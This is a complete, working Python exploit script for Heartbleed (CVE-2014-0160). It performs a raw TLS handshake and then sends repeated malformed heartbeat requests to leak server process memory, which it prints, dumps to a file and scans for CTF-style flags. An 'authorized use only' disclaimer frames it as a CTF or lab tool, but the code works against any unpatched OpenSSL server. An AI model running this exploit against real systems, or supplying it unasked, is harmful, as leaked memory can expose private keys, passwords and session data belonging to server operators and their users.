#!/usr/bin/env python3
"""
Heartbleed (CVE-2014-0160) tester — authorized use only.

This script performs a minimal TLS handshake (ClientHello → … → ServerHelloDone),
then sends malformed TLS Heartbeat requests whose declared length exceeds the
actual payload. Vulnerable OpenSSL servers (e.g., 1.0.1–1.0.1f) may respond with
process memory following the heartbeat payload. The script can optionally “warm”
an HTTP endpoint to encourage the target to place interesting data in memory.

USAGE
-----
  python3 heartbleed_tester.py <host> [-p 443] [--warm-port 80]
                               [--attempts 10] [--hb-per-conn 8]
                               [--warm-cycles 3] [--dump leak.bin]
                               [-v]

DISCLAIMER
----------
For educational/CTF/lab use only against systems you own or have explicit
permission to test. The author assumes no liability for misuse.

"""

from __future__ import annotations

import argparse
import logging
import re
import select
import socket
import struct
import sys
import time
from dataclasses import dataclass
from typing import Iterable, List, Optional, Tuple


# ------------------------ utils ------------------------
def h2b(s: str) -> bytes:
    """
    Convert a human-friendly hex string (whitespace allowed) to bytes.

    Args:
        s: Hexadecimal string; spacing and newlines are ignored.

    Returns:
        Raw bytes corresponding to the hex input.

    Raises:
        ValueError: If the string contains invalid hex.
    """
    return bytes.fromhex("".join(s.split()))


def hex_to_ascii_only(data: bytes) -> str:
    """
    Map bytes to a printable ASCII-only view, replacing non-printables with '.'.

    Args:
        data: Arbitrary byte sequence.

    Returns:
        A string containing only characters in the ASCII printable range.
    """
    return "".join(chr(b) if 32 <= b <= 126 else "." for b in data)


def recvall(sock: socket.socket, length: int, timeout: float = 5.0) -> Optional[bytes]:
    """
    Receive exactly `length` bytes from a socket, honoring a total timeout.

    Args:
        sock: Connected socket object (blocking mode is fine).
        length: Number of bytes to collect.
        timeout: Total budget (seconds) for the entire receive operation.

    Returns:
        The requested bytes, or None if the timeout elapses or the peer closes.
    """
    end = time.time() + timeout
    out = bytearray()
    while len(out) < length:
        remaining = end - time.time()
        if remaining <= 0:
            return None
        r, _, _ = select.select([sock], [], [], min(5.0, remaining))
        if not r:
            continue
        chunk = sock.recv(length - len(out))
        if not chunk:
            return None
        out += chunk
    return bytes(out)


def recv_tls_record(sock: socket.socket, timeout: float = 5.0) -> Tuple[Optional[int], Optional[int], Optional[bytes]]:
    """
    Receive a single TLS record from a connected TLS socket.

    The TLS record header is 5 bytes:
      - ContentType (1)
      - ProtocolVersion (2)
      - Length (2)
    Body is then read according to the length.

    Args:
        sock: Connected socket.
        timeout: Total timeout for header + body receive.

    Returns:
        (content_type, version_uint16, body_bytes) or (None, None, None) on error.
    """
    hdr = recvall(sock, 5, timeout)
    if hdr is None:
        return (None, None, None)
    typ = hdr[0]
    ver = int.from_bytes(hdr[1:3], "big")
    ln = int.from_bytes(hdr[3:5], "big")
    body = recvall(sock, ln, timeout)
    if body is None:
        return (None, None, None)
    return (typ, ver, body)


# -------------------- rolling aggregator --------------------
class LeakAgg:
    """
    Rolling aggregator of leaked bytes across multiple heartbeat responses.

    Keeps only a bounded tail to limit memory use and provides regex-based
    searches that can span record boundaries (e.g., for 'flag{...}').

    Attributes:
        cap: Maximum retained buffer size in bytes.
        buf: Internal bytearray holding the trailing window of data.
    """

    def __init__(self, cap: int = 8 << 20):
        self.cap = cap
        self.buf = bytearray()

    def add(self, chunk: bytes) -> None:
        """Append a chunk and enforce the capacity cap."""
        self.buf += chunk
        if len(self.buf) > self.cap:
            del self.buf[: len(self.buf) - self.cap]

    def search(self) -> List[str]:
        """
        Search for common CTF flag patterns spanning the rolling buffer.

        Returns:
            List of decoded matches (best-effort Latin-1 decode).
        """
        hits: List[str] = []
        for pat in (rb"flag\{[^}\r\n]{0,300}\}", rb"ctf\{[^}\r\n]{0,300}\}"):
            for m in re.finditer(pat, self.buf, flags=re.I):
                try:
                    hits.append(m.group(0).decode("latin1", "ignore"))
                except Exception:
                    # Ignore decoding issues for non-UTF payloads
                    pass
        return hits


# ------------------------ TLS blobs ------------------------
# TLS 1.1 ClientHello with heartbeat extension (classic PoC)
CLIENT_HELLO = h2b(
    """
    16 03 02 00 dc 01 00 00 d8 03 02 53 43 5b 90 9d 9b 72 0b bc
    0c bc 2b 92 a8 48 97 cf bd 39 04 cc 16 0a 85 03 90 9f 77 04
    33 d4 de 00 00 66 c0 14 c0 0a c0 22 c0 21 00 39 00 38 00 88
    00 87 c0 0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0 1b 00 16
    00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0 1f c0 1e 00 33 00 32
    00 9a 00 99 00 45 00 44 c0 0e c0 04 00 2f 00 96 00 41 c0 11
    c0 07 c0 0c c0 02 00 05 00 04 00 15 00 12 00 09 00 14 00 11
    00 08 00 06 00 03 00 ff 01 00 00 49 00 0b 00 04 03 00 01 02
    00 0a 00 34 00 32 00 0e 00 0d 00 19 00 0b 00 0c 00 18 00 09
    00 0a 00 16 00 17 00 08 00 06 00 07 00 14 00 15 00 04 00 05
    00 12 00 13 00 01 00 02 00 03 00 0f 00 10 00 11 00 23 00 00
    00 0f 00 01 01
"""
)


def build_hb_body(claim_kb: int) -> bytes:
    """
    Build a malformed Heartbeat request body claiming more bytes than provided.

    Format:
      - type:              1 (request)
      - payload_length:    big-endian uint16 (claimed length)
      - payload:           1 byte ('Z')
      - padding:           >=16 bytes for well-formedness

    Args:
        claim_kb: Claimed payload size, in kilobytes (clamped to [1..65535]).

    Returns:
        Encoded heartbeat request body.
    """
    claim = max(1, min(claim_kb * 1024, 0xFFFF))  # cap at 65535
    payload = b"Z"
    padding = b"Y" * 32
    return b"\x01" + struct.pack("!H", claim) + payload + padding


def build_hb_record(tls_version: int, claim_kb: int) -> bytes:
    """
    Wrap a heartbeat body into a TLS record (ContentType = 0x18).

    Args:
        tls_version: TLS version from previous records (e.g., 0x0302).
        claim_kb: Claimed payload size, in kilobytes.

    Returns:
        A complete TLS record containing the malformed heartbeat request.
    """
    body = build_hb_body(claim_kb)
    return b"\x18" + tls_version.to_bytes(2, "big") + len(body).to_bytes(2, "big") + body


# ------------------------ HTTP warm-up ------------------------
def warm_http(host: str, port: int = 80, path: str = "/warm", timeout: float = 0.6) -> None:
    """
    Best-effort HTTP GET to trigger server-side handlers that may load data
    into memory (e.g., /warm?regen=1&spray=...).

    Errors are suppressed to avoid blocking the main attack flow.

    Args:
        host: Target host.
        port: HTTP port (default: 80).
        path: Request path including query string.
        timeout: Socket connect/recv timeout in seconds.
    """
    try:
        with socket.create_connection((host, port), timeout=timeout) as ws:
            req = f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode()
            ws.sendall(req)
            try:
                ws.recv(256)  # best-effort drain
            except Exception:
                pass
    except Exception:
        pass  # never fail the attack if warm times out


# ------------------------ handshake helpers ------------------------
def send_client_hello(s: socket.socket) -> None:
    """
    Send a pre-constructed TLS ClientHello with the heartbeat extension.

    Args:
        s: Connected socket to the TLS port (plain TCP; we're speaking raw TLS).
    """
    s.sendall(CLIENT_HELLO)


def wait_for_server_hello_done(s: socket.socket) -> Optional[int]:
    """
    Read TLS records until a ServerHelloDone handshake message is observed.

    Args:
        s: Connected socket.

    Returns:
        The last seen TLS record version (uint16), or None on timeout/EOF.
    """
    last_ver = None
    while True:
        typ, ver, body = recv_tls_record(s, timeout=10.0)
        if typ is None:
            return None
        last_ver = ver
        # Handshake (0x16), first byte of body == 0x0E (ServerHelloDone)
        if typ == 0x16 and body and body[0] == 0x0E:
            return last_ver


# ------------------------ core flow ------------------------
@dataclass
class AttackConfig:
    """Configuration parameters for the Heartbleed test run."""
    host: str
    tls_port: int = 443
    warm_port: int = 80
    attempts: int = 10
    hb_per_conn: int = 8
    warm_cycles: int = 3
    dump_path: Optional[str] = None
    verbose: bool = False


def do_attack(cfg: AttackConfig) -> int:
    """
    Execute the Heartbleed probing sequence according to the given config.

    The routine:
      1) Establishes multiple TLS connections (attempts).
      2) For each connection:
         a) Sends ClientHello and waits for ServerHelloDone.
         b) Performs optional HTTP warm-up cycles to churn memory.
         c) Sends several malformed heartbeat records on the same TLS conn.
      3) Aggregates leaked bytes in a rolling window and searches for flags.

    Side effects:
      - Prints the ASCII view of each heartbeat payload to stdout (as requested).
      - Logs progress and warnings to stderr (via logging).
      - Optionally appends raw leaked payload bytes to a dump file.

    Args:
        cfg: Attack configuration.

    Returns:
        0 if a flag-like token was found, 1 otherwise.
    """
    logger = logging.getLogger("heartbleed")
    logger.debug("Starting attack with config: %s", cfg)

    agg = LeakAgg(cap=8 << 20)

    # Predefined mixed-size sprays to hit multiple malloc bins
    spray_sets = [
        "4k,8k,12k,16k,24k",
        "6k,10k,20k",
        "3k,5k,7k,9k,11k,15k",
    ]

    for attempt in range(cfg.attempts):
        logger.info("TLS connect %d/%d to %s:%d", attempt + 1, cfg.attempts, cfg.host, cfg.tls_port)
        try:
            with socket.create_connection((cfg.host, cfg.tls_port), timeout=5.0) as s:
                send_client_hello(s)
                ver = wait_for_server_hello_done(s)
                if ver is None:
                    logger.warning("No ServerHelloDone observed; continuing")
                    continue

                # --- Repeated warm cycles: regen + mixed sprays ---
                # for c in range(cfg.warm_cycles):
                #     qs = spray_sets[c % len(spray_sets)]
                #     warm_http(cfg.host, port=cfg.warm_port, path=f"/warm?regen=1&spray={qs}&noise=64&secret=letmein&name=Alice", timeout=0.5)
                #     time.sleep(0.02)
                #     warm_http(cfg.host, port=cfg.warm_port, path=f"/warm?spray={qs}&noise=64&secret=letmein&name=Alice", timeout=0.5)
                #     time.sleep(0.02)

                # --- Send several malformed heartbeats on this same TLS conn ---
                hb = build_hb_record(ver, 60)
                for j in range(cfg.hb_per_conn):
                    s.sendall(hb)
                    typ, _, body = recv_tls_record(s, timeout=5.0)
                    if typ is None:
                        logger.debug("Connection closed or timed out after heartbeat %d", j + 1)
                        break
                    if typ == 0x18 and body:
                        # 1) Always print ASCII heartbeat payload (your request)
                        ascii_view = hex_to_ascii_only(body)
                        print(ascii_view)

                        # 2) Add to rolling buffer & optionally dump
                        agg.add(body)
                        if cfg.dump_path:
                            try:
                                with open(cfg.dump_path, "ab") as f:
                                    f.write(body)
                            except Exception as e:
                                logger.error("Failed to write dump: %s", e)

                        # 3) Try to spot flags spanning records
                        hits = agg.search()
                        if hits:
                            print("[+] FLAG(s):", *hits, sep="\n    ")
                            return 0
                    elif typ == 0x15:
                        logger.info("Received TLS Alert; moving to next attempt")
                        break
        except Exception as e:
            logger.debug("Connection attempt failed: %s", e)

    print("[-] No flag observed. Increase REPEATS on server and/or attempts/hb_per_conn.")
    return 1


# ------------------------ CLI ------------------------
def _parse_args(argv: Optional[Iterable[str]] = None) -> AttackConfig:
    """
    Parse command-line arguments into an AttackConfig.

    Args:
        argv: Optional iterable of argument strings (defaults to sys.argv[1:]).

    Returns:
        Populated AttackConfig dataclass.
    """
    ap = argparse.ArgumentParser(description="Heartbleed (CVE-2014-0160) tester — authorized use only")
    ap.add_argument("host", help="Target host (IP or DNS name)")
    ap.add_argument("-p", "--port", dest="tls_port", type=int, default=443, help="TLS port (default: 443)")
    ap.add_argument("--warm-port", type=int, default=80, help="HTTP port for /warm (default: 80)")
    ap.add_argument("--attempts", type=int, default=10, help="TLS connections (default: 10)")
    ap.add_argument("--hb-per-conn", type=int, default=8, help="heartbeats per TLS connection (default: 8)")
    ap.add_argument("--warm-cycles", type=int, default=3, help="number of warm cycles before HB (default: 3)")
    ap.add_argument("--dump", dest="dump_path", help="append raw heartbeat payloads to file")
    ap.add_argument("-v", "--verbose", action="store_true", help="verbose logging to stderr")
    args = ap.parse_args(list(argv) if argv is not None else None)

    return AttackConfig(
        host=args.host,
        tls_port=args.tls_port,
        warm_port=args.warm_port,
        attempts=args.attempts,
        hb_per_conn=args.hb_per_conn,
        warm_cycles=args.warm_cycles,
        dump_path=args.dump_path,
        verbose=args.verbose,
    )


def main(argv: Optional[Iterable[str]] = None) -> int:
    """
    Program entry point.

    Configures logging based on the verbosity flag and launches the attack.
    """
    cfg = _parse_args(argv)
    logging.basicConfig(
        level=logging.DEBUG if cfg.verbose else logging.INFO,
        format="%(levelname)s: %(message)s",
    )
    try:
        return do_attack(cfg)
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
        return 130


if __name__ == "__main__":
    sys.exit(main())
